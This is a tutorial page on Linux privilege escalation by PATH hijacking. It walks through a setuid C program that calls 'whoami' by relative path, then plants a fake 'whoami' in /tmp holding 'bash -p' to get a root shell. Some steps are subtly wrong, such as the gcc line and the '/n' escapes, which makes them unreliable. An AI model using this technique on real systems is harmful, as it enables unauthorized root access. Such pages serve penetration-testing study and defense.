---
title: "test.c PATH Hijacking | Linux Privilege Escalation"
description: >-
  PATH Hijacking (test.c) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: route
layout:
  title:
    visible: true
---

# test.c PATH Hijacking

## What It Is

PATH hijacking abuses privileged programs or scripts that call commands without absolute paths. If the attacker controls a directory earlier in `PATH`, the privileged process can execute the attacker's binary. This specific page focuses on **PATH Hijacking (test.c)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
echo $PATH
strings <binary> | head
ltrace <binary> 2>/dev/null
```

## Examples

Create a file in the **/tmp/test.c** directory with the following content:

```c
#include <stdio.h>

int main(){
	setuid(0);
	printf("/n[+] Currently we are the next user: /n/n");
	system("/usr/bin/whoami");
	printf("/n[+] Currently we are the next user: /n/n");
	system("whoami");
	return 0;
}
```

Compile the script with **`gcc`** and create the test file with **`-o`** by giving it sudoers permissions:

```bash
gcc test -o test
```

<figure><img src="../../.gitbook/assets/Pasted image 20231122231237.png" alt="" width="563"><figcaption></figcaption></figure>

If you run the script and filter by "whoami", you will notice that it executes it first with the absolute path, then in **relative**. This is a serious issue if we **modify the $PATH**:

<figure><img src="../../.gitbook/assets/Pasted image 20231122231714.png" alt="" width="563"><figcaption></figcaption></figure>

Change **$PATH** and priority is given to /tmp path:

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20231122231954.png" alt="" width="563"><figcaption></figcaption></figure></div>

Next, **create the following file in the tmp** directory:

```bash
touch whoami
chmod +x whoami
```

**Insert** the following content in the file:

```bash
bash -p
```

Run the **script test** again and with the $PATH, get access to Bash as a **root user**:

<figure><img src="../../.gitbook/assets/Pasted image 20231122232625.png" alt="" width="563"><figcaption></figcaption></figure>
